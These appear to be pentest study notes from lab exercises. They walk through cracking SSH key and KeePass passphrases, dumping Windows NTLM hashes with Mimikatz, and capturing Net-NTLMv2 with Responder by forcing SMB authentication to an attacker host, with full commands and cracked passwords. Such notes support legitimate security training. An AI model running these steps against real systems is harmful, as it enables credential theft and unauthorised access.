## 🔐 SSH Private Key Passphrase Cracking (Pentest Notes)

### 🎯 Objective
Crack a passphrase-protected SSH private key (`id_rsa`) retrieved from a compromised web service (e.g., via Directory Traversal or exposed file manager).

---

### 🧾 Summary of Steps

#### 1. 📥 Access and Download Key
- Target web service: `http://192.168.50.201:8080`
- Login: `user / 121212`
- Files found:
  - `id_rsa`
  - `note.txt`

```bash
cat note.txt
```
Sample contents:
```
Dave's password list:
Window
rickc137
dave
superdave
megadave
umbrella

Note: New password policy requires 3 numbers, a capital letter, and a special character.
```

---

#### 2. 🔐 Test Private Key Manually

```bash
chmod 600 id_rsa
ssh -i id_rsa -p 2222 dave@192.168.50.201
# Prompted for passphrase
```

None of the passwords in `note.txt` worked directly.

---

### 🔄 Transform Key to Crackable Format

```bash
ssh2john id_rsa > ssh.hash
```

**Result (shortened):**
```
id_rsa:$sshng$6$16$7059e7...cfeadfb412288b183df308632...
```

➡️ Remove `id_rsa:` prefix to get pure hash.

---

### 🔎 Identify Hashcat Mode

```bash
hashcat -h | grep -i ssh
```

Relevant mode:
```
22921 | RSA/DSA/EC/OpenSSH Private Keys ($6$)
```

---

### ⚠️ Hashcat Fails

```bash
hashcat -m 22921 ssh.hash ssh.passwords -r ssh.rule --force
# Error: Token length exception
```

💡 Likely cause: AES-256-CTR not supported by Hashcat for this mode.

---

### ✅ Switch to John the Ripper

#### Create `ssh.rule` file:
```text
[List.Rules:sshRules]
c $1 $3 $7 $!
c $1 $3 $7 $@
c $1 $3 $7 $#
```

Append to JtR config:
```bash
sudo sh -c 'cat ssh.rule >> /etc/john/john.conf'
```

#### Create wordlist `ssh.passwords`:
```text
Window
rickc137
dave
superdave
megadave
umbrella
```

---

### 🚀 Crack with JtR

```bash
john --wordlist=ssh.passwords --rules=sshRules ssh.hash
```

**Result:**
```
Umbrella137!
```

---

### 🔓 Use the Cracked Passphrase

```bash
ssh -i id_rsa -p 2222 dave@192.168.50.201
# Enter passphrase: Umbrella137!
# ✅ Logged in successfully to Alpine Linux
```

---

### 🧠 Key Takeaways

- User password reuse + habit patterns are gold for cracking.
- Human-readable notes (like `note.txt`) often contain treasure.
- AES-256-CTR is unsupported in Hashcat for private key cracking.
- Always have a fallback tool like **John the Ripper**.
- Don’t underestimate custom rule files — they reduce cracking time massively.

---

### 🛠 Tools Used

| Tool         | Purpose |
|--------------|---------|
| `ssh2john`   | Convert private key to JtR/hashcat format |
| `hashcat`    | Initial (failed) cracking attempt |
| `john`       | Successfully cracked the passphrase |
| `custom rules` | Applied new password policy hints |
| `TinyFileManager` | Entry point for data exfiltration |

---

### 📌 Pro Tip
If `ssh2john` + `hashcat` fails, **don’t waste time** debugging mode errors — just switch to `john`, especially when the target uses modern OpenSSH with AES-256-CTR.


## 🧠 KeePass Cracking via Hashcat (Pentest Notes)

### 🧾 Objective
Crack the master password of a KeePass `.kdbx` file obtained during a penetration test or bug bounty assessment.

---

### ✅ Step-by-Step Process

#### 1. 🔍 Identify KeePass Installed
Use GUI or PowerShell to confirm KeePass is installed:

**PowerShell (optional):**
```powershell
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* | 
Select-Object DisplayName
```

#### 2. 📁 Locate KeePass Database Files
```powershell
Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue
```

#### 3. ⬇️ Transfer `.kdbx` File to Kali
For example: `C:\Users\jason\Documents\Database.kdbx`

Use `scp`, `smbclient`, or copy via RDP GUI.

---

### 🧰 Conversion and Cracking

#### 4. 🔄 Convert KeePass DB to Hash Format
```bash
keepass2john Database.kdbx > keepass.hash
```

#### 5. ✂️ Clean Up the Hash File
Remove the `Database:` prefix at the beginning of the line:

**Before:**
```
Database:$keepass$*2*60*0*...
```

**After:**
```
$keepass$*2*60*0*...
```

#### 6. 🔎 Find Correct Hashcat Mode
```bash
hashcat --help | grep -i keepass
# Output: 13400 | KeePass 1/2 (AES/Twofish)
```

#### 7. 🚀 Crack the Password with Hashcat
```bash
hashcat -m 13400 keepass.hash /usr/share/wordlists/rockyou.txt \
-r /usr/share/hashcat/rules/rockyou-30000.rule --force
```

---

### 💥 Result

```
$keepass$*... : qwertyuiop123!
```

Successfully cracked the master password. Open KeePass and input the password to unlock full credential access.

---

### 🧪 Tools Used

- 🧩 `keepass2john`
- ⚡ `hashcat`
- 📂 `rockyou.txt` wordlist
- 🔧 `rockyou-30000.rule` ruleset
- 🖥️ Windows RDP access
- 💾 `.kdbx` file

---

### 📝 Notes

- Weak master passwords = full vault compromise.
- KeePass DBs often reside in:
  - `C:\Users\<user>\Documents`
  - Cloud drives (OneDrive, Google Drive sync)
- Common file extension: `.kdbx`
- Always strip `Database:` prefix from `keepass2john` output.
- Mode `13400` is for KeePass 2.x (AES).

---

### 🔐 Tip
Look for `.kdbx` files in public shares, old backups, cloud buckets, or via exposed RDP. This vector can escalate quickly to **full credential domain pivoting**.

## 🧠 NTLM Hash Cracking (Pentest Notes)

### 🎯 Objective
Crack an NTLM hash retrieved from a local Windows machine using Mimikatz and Hashcat.

---

### 📝 Background on NTLM

- **NTLM = MD4(password in UTF-16LE)**
- No salt → vulnerable to precomputed rainbow tables & brute-force attacks
- Stored in `C:\Windows\System32\config\SAM`
- Requires SYSTEM access to extract
- NTLM is case-sensitive, unlike LM

---

### 🛠️ Extraction with Mimikatz

#### 🔓 1. Prereqs
- Admin or SYSTEM shell (e.g., via RDP)
- `SeDebugPrivilege` and `SeImpersonatePrivilege` enabled

#### 🧪 2. Run Mimikatz
```powershell
# Start PowerShell as Administrator
cd C:\tools
.\mimikatz.exe
```

Then, in Mimikatz:
```text
privilege::debug
token::elevate
lsadump::sam
```

Sample output:
```
User : nelly
Hash NTLM: 3ae8e5f0ffabb3a627672e1600f1ba10
```

---

### 📦 Prepare for Cracking

#### 💾 3. Save Hash on Kali
```bash
echo "3ae8e5f0ffabb3a627672e1600f1ba10" > nelly.hash
```

#### 🔢 4. Identify Hashcat Mode
```bash
hashcat --help | grep -i ntlm
# NTLM mode = 1000
```

---

### 🚀 Crack with Hashcat

#### 🧰 5. Crack Command
```bash
hashcat -m 1000 nelly.hash /usr/share/wordlists/rockyou.txt \
-r /usr/share/hashcat/rules/best64.rule --force
```

#### ✅ Sample Result
```
3ae8e5f0ffabb3a627672e1600f1ba10:nicole1
```

Password cracked successfully: `nicole1`

---

### 🧪 6. Confirm via RDP
```bash
# Use:
Username: nelly
Password: nicole1
```

---

### 🔎 Notes on NTLM Cracking

| Concept          | Details |
|------------------|---------|
| Hash Format      | 32-char hex string (MD4) |
| Common Toolchain | Mimikatz + Hashcat |
| Common Wordlist  | rockyou.txt |
| Rule Example     | best64.rule (efficient, small) |
| Cracking Speed   | Very fast due to unsalted hashes |
| Use Case         | Local accounts, RDP, lateral movement, PtH |
| Offline Attack   | Yes, totally |

---

### 🧠 Pro Tips

- Don’t use `sekurlsa::logonpasswords` if you just want hashes — `lsadump::sam` is faster and more focused.
- If the user is logged in, **LSASS will have their NTLM** hash cached.
- Use `PsExec` or `token::elevate` for SYSTEM if you're stuck as Administrator.
- NTLM can be used for **Pass-the-Hash** even if not cracked (see next section).

---

### 🛠️ Tools Used

| Tool        | Purpose |
|-------------|---------|
| `Mimikatz`  | Dump NTLM hashes from SAM/LSASS |
| `Hashcat`   | Crack NTLM offline |
| `rockyou.txt` | Dictionary wordlist |
| `best64.rule` | Small, effective rule mutation set |

---

Let me know if you want this turned into a `.md` file or extended with PtH examples!

## 🔓 Cracking Net-NTLMv2 (Pentest Notes)

### 🎯 Objective
Capture and crack a Net-NTLMv2 hash using **Responder** and **Hashcat**, then use the recovered credentials for RDP login.

---

### 🧠 What is Net-NTLMv2?

- A **challenge-response authentication protocol** used by Windows over the network
- Common in SMB, HTTP, FTP, and LDAP-based authentication
- Often used **instead of Kerberos** in legacy or misconfigured environments
- Vulnerable to **offline brute-force attacks**
- Common MITRE technique: **T1557 – Adversary-in-the-Middle**

---

### 📦 Why It Works

- Net-NTLMv2 responses are generated using the user's NT hash
- No salts → if you capture the challenge & response, you can **brute-force offline**
- You **don’t need elevated privileges** to capture the hash
- Can be captured using **Responder** and cracked with **Hashcat**

---

### 🛠 Tools Used

| Tool         | Purpose                              |
|--------------|---------------------------------------|
| `Responder`  | Capture Net-NTLMv2 hashes via SMB     |
| `Hashcat`    | Crack Net-NTLMv2 offline              |
| `nc`         | Bind shell to issue SMB connection    |

---

### 🔧 Step-by-Step: Hash Capture

#### 1. 🎯 Initial Access: Bind Shell as Unprivileged User

```bash
nc 192.168.50.211 4444
```

**Check user:**
```cmd
whoami
net user paul
```

✅ Running as `files01\paul` — unprivileged, but can be used to trigger SMB auth.

---

#### 2. 🧲 Set Up Responder on Kali

```bash
ip a  # Identify your interface (e.g., tap0)
sudo responder -I tun0
```

✅ SMB server now active.

---

#### 3. 💣 Trigger SMB Authentication From Victim

In the bind shell:
```cmd
dir \\192.168.119.2\test
```

✅ Responder captures:
```
[SMB] NTLMv2-SSP Username : FILES01\paul
[SMB] NTLMv2-SSP Hash     : paul::FILES01:<challenge>:<response>:<blob>
```

---

### 🧬 Step-by-Step: Crack Net-NTLMv2 Hash

#### 4. 💾 Save the Hash

```bash
cat > paul.hash
```

Contents:
```
paul::FILES01:1f9d4c51f6e74653:795f13...:0101...0000
```

#### 5. 🔍 Identify Hashcat Mode

```bash
hashcat --help | grep -i ntlm
# Mode 5600 = Net-NTLMv2
```

#### 6. ⚡ Crack with Hashcat

```bash
hashcat -m 5600 paul.hash /usr/share/wordlists/rockyou.txt --force
```

✅ Output:
```
...:123Password123
```

🔥 Password cracked: `123Password123`

---

### ✅ Step 7: Verify with RDP

Connect using:
- Host: `FILES01`
- User: `paul`
- Password: `123Password123`

Confirmed: RDP successful!

---

### 🧠 Key Takeaways

| Concept              | Value |
|----------------------|-------|
| No admin required    | Can capture Net-NTLMv2 as low-priv user |
| Responder            | Fastest way to collect hashes on LAN |
| Net-NTLMv2 (mode 5600) | Cracked offline using Hashcat |
| Cracked creds        | Can be reused for RDP, SMB, etc. |

---

### 🧠 Real-World Tips

- Use UNC paths (`\\attacker_ip\share`) in:
  - file uploads
  - browser redirects
  - malicious docs
- Can be used for **relay attacks** or password recovery
- Combine with **John the Ripper** for alternate cracking strategies
- Hashcat supports multithreaded GPU-based cracking = super fast

---

Let me know if you want this bundled with a Net-NTLMv1 example or a ready-to-run capture + crack script.
